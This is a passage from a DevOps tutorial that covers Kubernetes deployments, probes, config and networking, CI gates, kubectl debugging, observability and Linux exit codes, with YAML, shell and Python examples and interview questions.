First, check the `Dockerfile` `CMD`/`ENTRYPOINT`: if it uses shell form (`CMD npm start` or `CMD node server.js`), `/bin/sh` or `npm` is PID 1 and swallows `SIGTERM`. Switch to exec form (`CMD ["node", "server.js"]`). Second, check whether the Node process actually registers a `process.on("SIGTERM", ...)` listener that calls `server.close()` and closes open keep-alive sockets before exiting with `0`.

**Answer — Node.js graceful shutdown handler**

```javascript
let accepting = true;
const shutdown = (sig) => {
  accepting = false;
  console.log(`Caught ${sig}: closing HTTP server and DB pool`);
};

shutdown("SIGTERM");
// Caught SIGTERM: closing HTTP server and DB pool
console.log("Accepting new traffic:", accepting);   // Accepting new traffic: false
```

<a id="unit-3"></a>

## Unit 3 — Kubernetes for Developers

The six Kubernetes objects an application developer actually writes — Deployments, Pods, Probes, Resources, ConfigMaps/Secrets, and Services/Ingress — built on one unifying idea: the reconciliation loop.

<a id="9-k8s-reconcile"></a>

## 9. Kubernetes & the Reconciliation Loop

- **Model** `declarative` <!-- great -->
- **You write** `spec` (desired state) <!-- great -->
- **Cluster reports** `status` (actual state) <!-- good -->
- **Debugging** `compare spec vs status` <!-- great -->

Docker runs containers on *one* machine. Kubernetes solves what happens when you have many machines and multiple copies of your service: scheduling pods onto healthy nodes, replacing crashed containers automatically, routing traffic when IPs change, and rolling out new versions without downtime.

Everything in Kubernetes runs on one mechanism: the **reconciliation loop**. You submit YAML declaring your *desired state* (`spec`) to the API server, which stores it in `etcd`. Independent **controllers** constantly watch the API server, compare `spec` (what you asked for) against `status` (what is currently true), and take the smallest action to close the gap — forever.

> **Analogy** 🌡️
>
> **Picture it — a thermostat, not a light switch**
>
> A light switch is imperative: you flip it on, and if someone turns it off, it stays off. A thermostat is declarative: you set it to 21°C, and it continuously measures the room and nudges the heater. Open a window (a node dies) and the thermostat does not panic — it simply works until the room is 21°C again.

> **Interactive animation:** `k8s-reconcile` — rendered by the page script in the HTML version.

```yaml
# Every Kubernetes object shares this exact four-field skeleton
apiVersion: apps/v1
kind: Deployment
metadata:
  name: checkout-api
  namespace: prod
  labels:
    app: checkout-api
spec:                  # Desired state — what YOU write
  replicas: 3
  selector:
    matchLabels:
      app: checkout-api
  template:
    metadata:
      labels:
        app: checkout-api
    spec:
      containers:
        - name: api
          image: ghcr.io/acme/checkout:1.4.2
          ports:
            - containerPort: 8000
```

```bash
# Apply writes desired state to etcd — it returns BEFORE pods are running
kubectl apply -f deployment.yaml
# deployment.apps/checkout-api configured

# Wait for the controllers to actually converge
kubectl rollout status deployment/checkout-api --timeout=120s
# Waiting for deployment "checkout-api" rollout to finish: 1 of 3 updated replicas...
# deployment "checkout-api" successfully rolled out
```

- **Strength — self-healing and portable vocabulary** Rollouts, restarts, health checks, and service discovery work identically on EKS, GKE, AKS, and local `kind`/`k3d`.
- **Weakness — indirect failure modes** Because controllers are asynchronous, `kubectl apply` can succeed while the actual Pod fails 15 seconds later due to a typo in an image tag or missing secret.

> **Warning**
>
> **Never rely on `kubectl edit` in production as a permanent fix.** If your cluster uses GitOps (or the next CI deploy runs), your manual edit will be overwritten silently to match Git. Always commit fixes back to Git.

**Interview question**

*You run `kubectl apply -f deployment.yaml` and it exits with code 0. Does that mean your new code is serving live traffic?*

No. Exit code 0 only means the API server authenticated you, validated the YAML schema, and persisted your `spec` into `etcd`. From there, the Deployment controller creates a ReplicaSet, the ReplicaSet controller creates Pods, the Scheduler assigns them to nodes, and the `kubelet` pulls the image and runs readiness probes. Any of those asynchronous steps can fail. Always verify convergence with `kubectl rollout status`.

**Answer — model a reconciliation loop in Python**

```python
desired_replicas = 3
actual_pods = ["api-1", "api-2"]

while len(actual_pods) < desired_replicas:
    new_pod = f"api-{len(actual_pods) + 1}"
    actual_pods.append(new_pod)
    print(f"Reconcile: created {new_pod}")
# Reconcile: created api-3
print("Converged:", actual_pods)   # Converged: ['api-1', 'api-2', 'api-3']
```

<a id="10-pods-deployments"></a>

## 10. Pods, Deployments & Rolling Updates

- **Pod** `smallest deployable unit` <!-- good -->
- **Deployment** `manages ReplicaSets & rollouts` <!-- great -->
- **Rollback** `kubectl rollout undo` <!-- great -->

A **Pod** is the smallest thing Kubernetes schedules — typically one application container (plus an optional helper sidecar like a log shipper or proxy) sharing one IP address, one `localhost`, and shared volumes. You almost never create a bare Pod directly, because a bare Pod is never recreated if its node dies.

Instead, you write a **Deployment**. A Deployment owns a **ReplicaSet** (which keeps `N` identical Pods alive) and orchestrates zero-downtime **Rolling Updates**: when you change the container image, the Deployment creates a *new* ReplicaSet, scales it up gradually (`maxSurge`), waits for each new Pod to pass its readiness probe, and only then terminates old Pods (`maxUnavailable`).

> **Analogy** 🚌
>
> **Picture it — swapping buses on a live route**
>
> You never pull all three old buses off the road at once to swap in new ones. You bring one new bus onto the route, verify its doors open and passengers can board (readiness probe), and only then retire one old bus — repeating until the whole fleet is upgraded.

> **Interactive animation:** `rollout` — rendered by the page script in the HTML version.

```yaml
apiVersion: apps/v1
kind: Deployment
metadata:
  name: orders-api
spec:
  replicas: 4
  revisionHistoryLimit: 5
  strategy:
    type: RollingUpdate
    rollingUpdate:
      maxSurge: 1           # Allow up to 5 pods during rollout
      maxUnavailable: 0     # Never drop below 4 ready pods
  selector:
    matchLabels:
      app: orders-api
  template:
    metadata:
      labels:
        app: orders-api
    spec:
      terminationGracePeriodSeconds: 30
      containers:
        - name: api
          image: ghcr.io/acme/orders@sha256:9f2c8b1a...
          ports:
            - containerPort: 8000
```

```bash
# Watch rollout progress and check revision history
kubectl rollout history deployment/orders-api
# REVISION  CHANGE-CAUSE
# 1         <none>
# 2         <none>

# Instant rollback to the previous ReplicaSet if errors spike
kubectl rollout undo deployment/orders-api
# deployment.apps/orders-api rolled back
```

- **Strength — zero-downtime deploys and instant rollbacks** Keeping `maxUnavailable: 0` and retaining old ReplicaSets makes both forward rollouts and rollbacks fast and safe.
- **Weakness — two versions run side-by-side during rollouts** Because v1 and v2 serve traffic simultaneously during a rolling update, APIs and database schemas must stay backward-compatible across adjacent versions.

> **Warning**
>
> **Pods are cattle, not pets.** Never SSH into a Pod to patch code or store local files inside it — Kubernetes can evict and replace any Pod at any moment.

**Interview question**

*With `replicas: 4`, `maxSurge: 1`, and `maxUnavailable: 0`, what is the maximum number of Pods running during a rolling update, and what happens if the first new Pod never becomes Ready?*

At most `4 + 1 = 5` Pods run simultaneously (`4` old Ready Pods plus `1` new Pod starting up). If the new Pod fails its readiness probe, the rollout **freezes right there**: Kubernetes refuses to terminate any of the 4 healthy old Pods, so production stays 100% available while your CI/CD pipeline times out and alerts you.

**Answer — compute rolling update bounds**

```python
replicas, max_surge, max_unavail = 4, 1, 0
max_total = replicas + max_surge
min_ready = replicas - max_unavail
print(f"Max pods: {max_total}, Min ready: {min_ready}")   # Max pods: 5, Min ready: 4
```

<a id="11-probes-resources"></a>

## 11. Probes, Requests, Limits & OOMKilled

- **Readiness** `can it take traffic?` <!-- great -->
- **Liveness** `is it deadlocked?` <!-- good -->
- **Requests** `scheduler guarantee` <!-- great -->
- **Memory limit** `exceed = Exit 137` <!-- bad -->

Most "our Kubernetes deploy dropped traffic" incidents come from missing or misconfigured **probes** and **resource limits**:

1. **Readiness probe**: Tells the Service whether this Pod is ready to receive requests. Failing readiness *removes the Pod from the load balancer* without killing it.
2. **Liveness probe**: Tells the `kubelet` whether the process is wedged or deadlocked. Failing liveness *restarts the container*.
3. **Startup probe**: Gives slow-booting apps (JVM, ML models) extra time before liveness starts checking.
4. **Requests vs Limits**: **Requests** are what the scheduler reserves on a node (guaranteed minimum). **Limits** are the hard ceiling: hitting a **CPU limit** *throttles* (slows down) your app; hitting a **memory limit** triggers the Linux OOM killer and immediately terminates your container with **Exit Code 137 (`OOMKilled`)**.

> **Analogy** 🩺
>
> **Picture it — a restaurant host vs a paramedic**
>
> A **readiness probe** is the host at the front desk: "This table is still being cleaned — seat new guests at another table for now." A **liveness probe** is a paramedic: "This kitchen has caught fire — shut it down and restart." Never put a database check inside a liveness probe, or a 5-second database blip will cause Kubernetes to restart your entire fleet at once!

> **Interactive animation:** `probes` — rendered by the page script in the HTML version.

> **Interactive animation:** `resources-qos` — rendered by the page script in the HTML version.

```yaml
containers:
  - name: api
    image: ghcr.io/acme/api:1.4.2
    ports:
      - containerPort: 8000
    resources:
      requests:
        cpu: "250m"         # 0.25 vCPU guaranteed by scheduler
        memory: "256Mi"     # 256 MiB reserved on node
      limits:
        memory: "512Mi"     # Hard cap: exceeding triggers OOMKilled (Exit 137)
    startupProbe:
      httpGet: { path: /healthz, port: 8000 }
      failureThreshold: 30
      periodSeconds: 2      # Up to 60s to finish booting
    readinessProbe:
      httpGet: { path: /readyz, port: 8000 }
      periodSeconds: 5
      failureThreshold: 2
    livenessProbe:
      httpGet: { path: /healthz, port: 8000 }
      periodSeconds: 10
      failureThreshold: 3
```

```bash
# Confirm whether a restarted pod was OOMKilled
kubectl describe pod orders-api-7f9b6c-x2k9p | grep -A 5 "Last State"
#     Last State:     Terminated
#       Reason:       OOMKilled
#       Exit Code:    137
#       Started:      Tue, 08 Dec 2026 10:12:04 +0000
#       Finished:     Tue, 08 Dec 2026 10:19:41 +0000
```

- **Strength — safe rollouts and predictable bin-packing** Accurate probes prevent traffic from hitting half-booted pods, and accurate requests let the cluster pack workloads without starving neighbours.
- **Weakness — aggressive CPU limits cause tail-latency spikes** Setting low CPU limits (`cpu: 500m`) throttles bursty apps (GC pauses, TLS handshakes) even when the node has spare CPU. Many teams set CPU *requests* without CPU *limits*, while always setting *both* memory requests and limits.

> **Warning**
>
> **Never check downstream dependencies (Postgres, Redis, third-party APIs) in a `livenessProbe`.** If Postgres blips for 10 seconds, every Pod fails liveness, Kubernetes restarts your whole fleet simultaneously, and when Postgres recovers it gets crushed by a thundering herd of cold starts.

**Interview question**

*What is the difference between `/healthz` (liveness) and `/readyz` (readiness) in your application code?*

`/healthz` should be cheap and local: it returns `200 OK` if the event loop / process itself is alive and not deadlocked. `/readyz` returns `200 OK` only when the app has finished warming caches, loaded config, can reach critical dependencies, and is *not* currently draining after `SIGTERM`. Returning `503` from `/readyz` gracefully pulls the Pod out of rotation without restarting it.

**Answer — separate `/healthz` and `/readyz` logic**

```python
state = {"booted": True, "draining": False, "db_ok": False}

def healthz():
    return 200 if state["booted"] else 500

def readyz():
    if state["draining"] or not state["db_ok"]:
        return 503
    return 200

print("Liveness /healthz:", healthz())    # Liveness /healthz: 200
print("Readiness /readyz:", readyz())     # Readiness /readyz: 503
```

<a id="12-k8s-config-networking"></a>

## 12. ConfigMaps, Secrets, Services & Ingress

- **ConfigMap** `non-sensitive config` <!-- good -->
- **Secret** `base64, NOT encrypted` <!-- ok -->
- **Service** `stable DNS + load balancer` <!-- great -->
- **Ingress** `HTTP host/path routing + TLS` <!-- great -->

Because images are immutable, you inject environment-specific settings at runtime via **ConfigMaps** (plain key-value settings or config files) and **Secrets** (API keys, DB passwords, TLS certs). Note that Kubernetes `Secret` YAML is only *base64-encoded*, not encrypted — never commit raw `Secret` YAML to Git.

Because Pods get a brand-new IP address every time they restart, no service ever calls a Pod IP directly. A **Service** (`ClusterIP`) gives a group of matching Pods one stable virtual IP and internal DNS name (`orders-api.prod.svc.cluster.local`), automatically tracking only **Ready** Pods via `EndpointSlice` objects. To expose HTTP/HTTPS traffic from the internet into the cluster, an **Ingress** (or Gateway API) terminates TLS and routes by hostname and URL path to the right Service.

> **Analogy** ☎️
>
> **Picture it — a company switchboard and receptionist**
>
> Individual employees (Pods) move desks every week. A **Service** is the department's internal phone extension (`billing`) that always rings whoever is currently at their desk and ready to talk. An **Ingress** is the building receptionist who takes outside visitors (`https://api.acme.com/orders`) and directs them to the right department extension.

> **Interactive animation:** `config-update` — rendered by the page script in the HTML version.

> **Interactive animation:** `k8s-networking` — rendered by the page script in the HTML version.

```yaml
# Service + Ingress wiring external HTTPS traffic to Ready pods on port 8000
apiVersion: v1
kind: Service
metadata:
  name: orders-api
spec:
  selector:
    app: orders-api
  ports:
    - port: 80
      targetPort: 8000
---
apiVersion: networking.k8s.io/v1
kind: Ingress
metadata:
  name: orders-ingress
spec:
  ingressClassName: nginx
  rules:
    - host: api.acme.com
      http:
        paths:
          - path: /orders
            pathType: Prefix
            backend:
              service:
                name: orders-api
                port:
                  number: 80
```

```bash
# Check that your Service actually matched Ready pods (empty = selector mismatch!)
kubectl get endpoints orders-api
# NAME         ENDPOINTS                                       AGE
# orders-api   10.244.1.14:8000,10.244.2.9:8000                4d

# Injecting ConfigMap & Secret keys into a container via envFrom or valueFrom
kubectl create configmap api-config --from-literal=LOG_LEVEL=info --dry-run=client -o yaml | head -6
# apiVersion: v1
# data:
#   LOG_LEVEL: info
# kind: ConfigMap
# metadata:
#   name: api-config
```

- **Strength — decoupled config and zero-config service discovery** Apps simply call `http://orders-api` inside the same namespace without hardcoding IPs or maintaining custom load-balancer lists.
- **Weakness — `env` updates do not hot-reload** Updating a ConfigMap or Secret does *not* update environment variables in already-running Pods; you must trigger a rolling restart (or mount as a volume and reload in app code).

> **Warning**
>
> **A `Service` returning `Connection refused` or `503` almost always has empty `Endpoints`.** Check `kubectl get endpoints <service>` first: if it says `<none>`, either the Service's `selector` labels do not match the Pod template's `labels`, or every Pod is failing its `readinessProbe`.

**Interview question**

*You updated a ConfigMap key `FEATURE_TIMEOUT_MS` from `2000` to `5000` with `kubectl apply`, but your Python pods still see `2000` in `os.environ`. Why?*

Linux processes inherit environment variables once at process startup; the kernel never mutates a running process's `environ` when a Kubernetes ConfigMap changes. To pick up the new value, roll the Deployment (`kubectl rollout restart deployment/orders-api`), or use a tool like Kustomize `configMapGenerator` which appends a content hash to the ConfigMap name so every config edit automatically triggers a rolling update.

**Answer — decode Kubernetes base64 Secret values safely**

```python
import base64

encoded = base64.b64encode(b"super-secret-token").decode()
decoded = base64.b64decode(encoded).decode()
print("Base64 in YAML:", encoded)   # Base64 in YAML: c3VwZXItc2VjcmV0LXRva2Vu
print("Decoded value:", decoded)    # Decoded value: super-secret-token
```

<a id="unit-4"></a>

## Unit 4 — Shipping & Debugging Basics

How your code passes automated CI gates, how to diagnose broken Pods in minutes with `kubectl`, and how to emit logs and metrics that actually help you at 2 AM.

<a id="13-ci-pipelines"></a>

## 13. Continuous Integration — The Gate on `main`

- **Target runtime** `< 10 minutes` <!-- great -->
- **Order** `lint → unit → build → integration` <!-- great -->
- **Rule** `green main always` <!-- great -->

**Continuous Integration (CI)** is the automated quality gate that runs on every pull request and every merge to `main`. Its job is to answer one question as quickly as possible: *"If we merge this commit right now, does the project still lint, compile, pass tests, and build a valid image?"*

Fast feedback is the secret to useful CI. Order stages from fastest and cheapest to slowest: lint and type-checks first (15 seconds), unit tests next (1 minute), then container build and integration tests. Cache dependencies (`pip`, `npm`, Docker BuildKit layers) so CI doesn't re-download the internet on every commit.

> **Analogy** 🛂
>
> **Picture it — airport security lanes**
>
> You check boarding passes (lint/typecheck) in 5 seconds before putting bags through the X-ray (unit tests) and doing secondary screening (integration tests). Catching an expired pass at the front of the line saves everyone 20 minutes.

> **Interactive animation:** `ci-pipeline` — rendered by the page script in the HTML version.

```yaml
# .github/workflows/ci.yml — fast, cached PR gate
name: CI
on:
  pull_request:
  push:
    branches: [main]

jobs:
  verify:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-python@v5
        with:
          python-version: "3.12"
          cache: "pip"
      - run: pip install -r requirements.txt
      - run: ruff check .
      - run: pytest -q
```

```bash
# Run the exact same checks locally before pushing so CI stays green
ruff check . && pytest -q
# All checks passed!
# 42 passed in 1.18s
```

- **Strength — catches regressions while context is fresh** A failure 2 minutes after you push is effortless to fix; the same failure found 3 weeks later during release prep is a forensic investigation.
- **Weakness — flaky tests destroy trust** If developers learn to click "Re-run failed jobs" until a flaky test turns green, CI stops being a gate and becomes a slot machine. Quarantine or fix flaky tests immediately.

> **Warning**
>
> **Never skip CI checks with `--no-verify` or admin override to "ship a quick hotfix".** Hotfixes written under stress are statistically the *most* likely commits to contain a typo or syntax error.

**Interview question**

*Your team's CI pipeline takes 38 minutes per pull request, so developers batch huge PRs and stop running tests early. What three changes cut that time in half without losing test coverage?*

1. **Fail fast and run in parallel**: split lint, unit tests, and frontend/backend suites into parallel jobs so total wall-clock time equals the slowest single job, not the sum.
2. **Cache dependencies and Docker layers**: enable GitHub Actions dependency caching and BuildKit registry cache (`cache-from` / `cache-to`).
3. **Move slow end-to-end tests off the inner loop**: keep fast, deterministic unit and contract tests on every push, and run heavy browser/E2E suites on merge queues or nightly schedules.

**Answer — calculate sequential vs parallel CI wall-clock time**

```python
stages_mins = {"lint": 1, "unit": 4, "build": 5, "integration": 8}
sequential = sum(stages_mins.values())
parallel_after_lint = stages_mins["lint"] + max(stages_mins["unit"], stages_mins["build"]) + stages_mins["integration"]
print(f"Sequential: {sequential}m, Parallelized: {parallel_after_lint}m")
# Sequential: 18m, Parallelized: 14m
```

<a id="14-kubectl-debugging"></a>

## 14. `kubectl` & Debugging Failing Pods

- **First command** `kubectl get pods` <!-- great -->
- **Why it failed** `kubectl describe pod` <!-- great -->
- **App output** `kubectl logs --previous` <!-- great -->

When a deploy breaks in Kubernetes, 95% of developer debugging comes down to **four `kubectl` commands** and **four failure states**:

1. **`Pending`**: The scheduler could not place the Pod on any node (insufficient CPU/memory requests, unbound PVC, or taint/affinity mismatch). Look at the `Events` section of `kubectl describe pod`.
2. **`ImagePullBackOff`**: The `kubelet` could not pull the container image (typo in image name/tag, private registry missing `imagePullSecret`, or deleted tag).
3. **`CrashLoopBackOff`**: The container started and exited non-zero repeatedly (missing env var, syntax error, failed DB connection, or `OOMKilled` Exit 137). Run `kubectl logs <pod> --previous` to see the crash before it restarted.
4. **Pod is `Running` but returns `502` / `503`**: Either the readiness probe is failing (`0/1 READY`), the Service selector doesn't match Pod labels (`kubectl get endpoints` is empty), or the container listens on `127.0.0.1` instead of `0.0.0.0`.

> **Analogy** 🔍
>
> **Picture it — a doctor's triage order**
>
> Check vital signs first (`get pods`), read the chart and recent events (`describe pod`), listen to the patient's last words (`logs --previous`), and only then run a live diagnostic (`exec` or `port-forward`).

> **Interactive animation:** `kubectl-debug` — rendered by the page script in the HTML version.

```bash
# 1. Spot the failing pod and its READY / STATUS / RESTARTS columns
kubectl get pods -n prod
# NAME                          READY   STATUS             RESTARTS      AGE
# orders-api-6d8f7b9c4-k2p9m    0/1     CrashLoopBackOff   4 (45s ago)   3m

# 2. Read scheduling/pull/OOM events and Last State exit code
kubectl describe pod orders-api-6d8f7b9c4-k2p9m -n prod | tail -n 8
# Events:
#   Type     Reason     Age    Message
#   Normal   Scheduled  3m     Successfully assigned prod/orders-api-6d8f7b9c4-k2p9m to node-2
#   Normal   Pulled     2m     Container image "ghcr.io/acme/orders:1.4.3" already present
#   Warning  BackOff    45s    Back-off restarting failed container api

# 3. Read logs from the PREVIOUS crashed instance (not the empty restarting one)
kubectl logs orders-api-6d8f7b9c4-k2p9m -n prod --previous --tail=20
# RuntimeError: Missing required env var STRIPE_WEBHOOK_SECRET

# 4. Bypass Ingress/Service to test a single Pod directly from your laptop
kubectl port-forward pod/orders-api-6d8f7b9c4-k2p9m 8080:8000 -n prod
# Forwarding from 127.0.0.1:8080 -> 8000
```

- **Strength — systematic, repeatable triage** Following `get` → `describe` → `logs --previous` → `get endpoints` isolates cluster vs app bugs in under two minutes.
- **Weakness — `kubectl logs` only keeps the current and one previous container** Once a Pod is deleted or restarted multiple times, local container logs are gone unless shipped to a central log store.

> **Warning**
>
> **Always pass `--previous` (`-p`) when checking logs of a `CrashLoopBackOff` Pod.** Without `-p`, `kubectl logs` often returns empty output because the container just restarted 1 second ago.

**Interview question**

*A Pod shows `STATUS: Running`, `READY: 0/1`, and `RESTARTS: 0`. Users get `503 Service Unavailable`. What is happening and how do you confirm it?*

The container process is alive and not crashing (hence `Running` and `RESTARTS: 0`), so its liveness probe is passing — or not set. However, its **readiness probe is failing**, which keeps `READY` at `0/1` and removes the Pod IP from the Service's `Endpoints`, causing the Ingress to return `503`. Confirm with `kubectl describe pod <name>` (look for `Warning Unhealthy Readiness probe failed`) and test the probe endpoint directly via `kubectl port-forward`.

**Answer — map Pod status to the first debugging command**

```python
triage = {
    "Pending": "kubectl describe pod <pod>  # check FailedScheduling events",
    "ImagePullBackOff": "kubectl describe pod <pod>  # verify image tag & imagePullSecrets",
    "CrashLoopBackOff": "kubectl logs <pod> --previous  # inspect crash traceback",
    "Running (0/1 Ready)": "kubectl describe pod <pod>  # inspect Readiness probe failure",
}
print(triage["CrashLoopBackOff"])
# kubectl logs <pod> --previous  # inspect crash traceback
```

<a id="15-observability-basics"></a>

## 15. Observability Basics — Structured Logs, Metrics & Health

- **Logs** `JSON to stdout` <!-- great -->
- **Metrics** `rate, errors, duration` <!-- great -->
- **Traces** `request path across services` <!-- good -->

Once your code runs inside ten ephemeral Pods behind a load balancer, `print("here 2")` and SSHing into servers stop working. **Observability** means instrumenting your application so you can ask *new* questions about why production is misbehaving without deploying a debug build. It rests on three complementary signals:

1. **Structured logs**: JSON lines written to `stdout` with consistent fields (`timestamp`, `level`, `service`, `request_id`, `user_id`, `duration_ms`) so log search engines can filter by key instead of fragile regexes.
2. **Metrics**: Cheap numeric counters and histograms aggregated over time — start with the **RED** method for every service: **R**ate (requests/sec), **E**rrors (failed requests/sec), and **D**uration (p50/p95/p99 latency).
3. **Traces**: A single `trace_id` propagated across HTTP headers (`traceparent`) so you can see how one slow user request spent time across API, auth, Postgres, and Redis.

> **Analogy** 🚗
>
> **Picture it — a car's dashboard vs its black box**
>
> **Metrics** are the dashboard gauges (speed, RPM, engine temp) — they tell you *something is wrong right now*. **Traces** are the route timeline showing which traffic light slowed you down. **Logs** are the mechanic's detailed fault codes explaining *why* cylinder 3 misfired.

> **Interactive animation:** `observability-pillars` — rendered by the page script in the HTML version.

```python
import json, time

def log_event(level, event, **fields):
    record = {
        "ts": "2026-12-08T10:15:00Z",
        "level": level,
        "service": "orders-api",
        "event": event,
        **fields,
    }
    print(json.dumps(record))

log_event("INFO", "order_created", request_id="req_8f2a", order_id=4201, duration_ms=34)
# {"ts": "2026-12-08T10:15:00Z", "level": "INFO", "service": "orders-api", "event": "order_created", "request_id": "req_8f2a", "order_id": 4201, "duration_ms": 34}
```

- **Strength — searchable, low-noise debugging** A single `request_id` correlates every log line and trace span for a failing user request across all Pods.
- **Weakness — logging PII or high-cardinality metrics breaks budgets** Dumping raw credit cards, passwords, or full request bodies into logs is a security incident; attaching unbounded `user_id` labels to Prometheus metrics explodes memory.

> **Warning**
>
> **Never log secrets, Authorization headers, session tokens, or raw PII.** Logs are typically readable by every engineer on the team and stored for 30–90 days in third-party aggregators.

**Interview question**

*Why do production teams alert on metrics rather than logs, and when do you switch from metrics to logs during an outage?*

Metrics are pre-aggregated numbers that are cheap to query every 15 seconds and mathematically reliable for thresholds (e.g., "5xx error rate > 1% for 5 minutes"). Logs are expensive to scan in real time and miss silent failures where nothing was logged. During an outage, **metrics** page you and tell you *which service and endpoint* degraded; **traces** show *which downstream call* failed; and **logs** give you the exact stack trace and `request_id` to fix the code.

**Answer — compute RED summary from request records**

```python
requests = [
    {"status": 200, "ms": 22},
    {"status": 200, "ms": 35},
    {"status": 500, "ms": 180},
    {"status": 200, "ms": 28},
]
total = len(requests)
errors = sum(1 for r in requests if r["status"] >= 500)
p95_approx = sorted(r["ms"] for r in requests)[-1]
print(f"Rate: {total} req, Errors: {errors}/{total} ({errors/total:.0%}), Max: {p95_approx}ms")
# Rate: 4 req, Errors: 1/4 (25%), Max: 180ms
```

<a id="16-basic-recap"></a>

## 16. Basic Recap

You now have the complete everyday DevOps, Docker, and Kubernetes toolkit for an application developer. Here is the entire Basic track on one screen:

1. **Flow & Git (§1–§3)**: Shrink batch sizes to improve all four DORA metrics together; use short-lived branches on `main`; commit lockfiles and install with `--frozen-lockfile` / `npm ci`; build one immutable artifact and promote its digest.
2. **Docker (§4–§8)**: Containers are isolated Linux processes (namespaces + cgroups), not VMs. Order Dockerfile instructions from stable to volatile for fast layer caching; use multi-stage builds + `--mount=type=secret` for small, clean images; bind to `0.0.0.0`; persist data in named volumes; wire local dependencies in `compose.yaml` with healthchecks; use exec-form `CMD` and handle `SIGTERM`.
3. **Kubernetes (§9–§12)**: Everything is desired state (`spec`) reconciled against actual state (`status`). Deploy stateless services with `Deployment` (`maxUnavailable: 0`); separate `/healthz` (liveness) from `/readyz` (readiness); set CPU requests and memory requests + limits (exceeding memory limit = `OOMKilled` Exit 137); inject config with ConfigMaps/Secrets; expose Pods with `Service` + `Ingress`.
4. **Shipping & Debugging (§13–§15)**: Keep CI fast and cached; debug failing Pods in order (`get pods` → `describe pod` → `logs --previous` → `get endpoints` → `port-forward`); emit structured JSON logs to `stdout` and track RED metrics.

**You can now:**

- Write a clean, cached, non-root, multi-stage `Dockerfile` and local `compose.yaml` for any backend service.
- Author a production-safe Kubernetes `Deployment`, `Service`, `Ingress`, `ConfigMap`, and probes without guessing.
- Diagnose `Pending`, `ImagePullBackOff`, `CrashLoopBackOff`, `OOMKilled`, and `502`/`503` errors systematically.

Ready to go deeper? **Advanced (Units 5–9)** opens the hood on Linux and container internals, production Kubernetes architecture, Terraform, GitOps, zero-downtime database migrations, OpenTelemetry, SLOs, and supply-chain security.

---

<a id="advanced"></a>

## Advanced

Everything a senior or staff developer needs to own production services end-to-end: Linux and container internals, deep Kubernetes networking and scaling, Terraform, GitOps, zero-downtime database migrations, OpenTelemetry, SLOs, incident response, and supply-chain security.

<a id="unit-5"></a>

## Unit 5 — Container & Linux Internals

What actually happens in the Linux kernel when a container boots, writes files, gets throttled, pushes to a registry, or runs hardened in production.

<a id="17-linux-foundations"></a>

## 17. Linux Foundations for Developers

- **Exit codes** `0` ok, `128+N` killed by signal `N` <!-- great -->
- **Limits** `ulimit -n` open file descriptors <!-- good -->
- **Inspection** `/proc/<pid>/` virtual filesystem <!-- great -->

In §4 you saw that a container is just a Linux process. Because production Linux servers and containers run on the exact same kernel primitives, four Linux concepts explain most "mysterious" production bugs: **exit codes**, **signals**, **file descriptors**, and **`/proc`**.

When a process dies from a signal `N`, shells and Kubernetes report exit code `128 + N`: `SIGTERM` (15) becomes `143`, `SIGKILL` (9) becomes `137`, and `SIGSEGV` (11) becomes `139`. Meanwhile, *everything* in Linux — regular files, sockets, pipes, epoll instances — consumes a **file descriptor (FD)**. If your HTTP client leaks connections and hits `EMFILE: Too many open files`, your service stops accepting new requests even with 90% free RAM and CPU.

> **Analogy** 🗂️
>
> **Picture it — a coat-check counter with numbered tickets**
>
> Every open file or TCP socket takes one numbered ticket (file descriptor) from your process's rack (`ulimit -n`). If you never return tickets by closing sockets, the rack runs empty and the host turns away every new guest at the door.

### Reading `/proc` and decoding exit codes

Every running process exposes its live kernel state under `/proc/<pid>/`: `cmdline` (exact startup args), `environ` (inherited env vars), `fd/` (every open socket/file), and `limits` (soft/hard resource caps).

```python
SIGNALS = {9: "SIGKILL (OOM or force kill)", 11: "SIGSEGV (segfault)", 15: "SIGTERM (graceful stop)"}

def decode_exit_code(code):
    if code == 0:
        return "Clean exit"
    if code > 128 and (code - 128) in SIGNALS:
        return f"Killed by signal {code - 128}: {SIGNALS[code - 128]}"
    return f"Application error (exit {code})"

for c in (0, 1, 137, 143):
    print(f"{c:>3} -> {decode_exit_code(c)}")
#   0 -> Clean exit
#   1 -> Application error (exit 1)
# 137 -> Killed by signal 9: SIGKILL (OOM or force kill)
# 143 -> Killed by signal 15: SIGTERM (graceful stop)
```

```bash
# Count open file descriptors for PID 1 inside a running container
ls /proc/1/fd | wc -l
# 42

# Check soft/hard open-file limits for a process
grep "Max open files" /proc/1/limits
# Max open files            1048576              1048576              files
```

- **Strength — root-cause clarity without guessing** Knowing `137 = 128 + 9` and checking `/proc/<pid>/fd` turns vague "pod crashed" tickets into exact diagnoses in seconds.
- **Weakness — containers share host kernel tunables** Global `sysctl` limits (like `net.core.somaxconn` or `fs.inotify.max_user_watches`) are host-level; a noisy container can still exhaust host conntrack tables or inotify watches.

> **Interview**
>
> **What interviewers probe:** "A container exited with code 137 — was it definitely OOMKilled?" Not necessarily! Exit 137 simply means `SIGKILL` (128 + 9). It could be the OOM killer, *or* `kubelet` sending `SIGKILL` because the app ignored `SIGTERM` for 30 seconds. Always check `OOMKilled: true/false` in `kubectl describe pod`.

**Interview question**

*Your Go microservice suddenly logs `accept tcp [::]:8080: accept4: too many open files` under peak load, while CPU is at 15% and RAM is at 30%. What caused it and how do you investigate?*

The service exhausted its per-process file descriptor limit (`RLIMIT_NOFILE`), usually because outbound HTTP responses weren't closed (`defer resp.Body.Close()`), a DB pool wasn't bounded, or `ulimit -n` was left at a tiny default like `1024`. Inspect `ls /proc/<pid>/fd | wc -l` and `ss -s` to see whether leaked sockets are stuck in `ESTABLISHED` or `CLOSE_WAIT`, fix the leak in app code, and verify container `nofile` limits.

**Answer — inspect FD pressure threshold in Python**

```python
open_fds, soft_limit = 980, 1024
pct = open_fds / soft_limit * 100
print(f"FD usage: {open_fds}/{soft_limit} ({pct:.1f}%) - alert={pct > 80}")
# FD usage: 980/1024 (95.7%) - alert=True
```

<a id="18-container-internals"></a>

## 18. Container Internals: OverlayFS, Namespaces & cgroups v2

- **Filesystem** `OverlayFS (copy-on-write)` <!-- great -->
- **Isolation** `6+ Linux namespaces` <!-- good -->
- **Throttling** `CFS quota in cgroups v2` <!-- ok -->

In §4 and §5 we used the hotel-room and layer-cake mental models. Under the hood, three Linux kernel mechanisms actually implement a container:

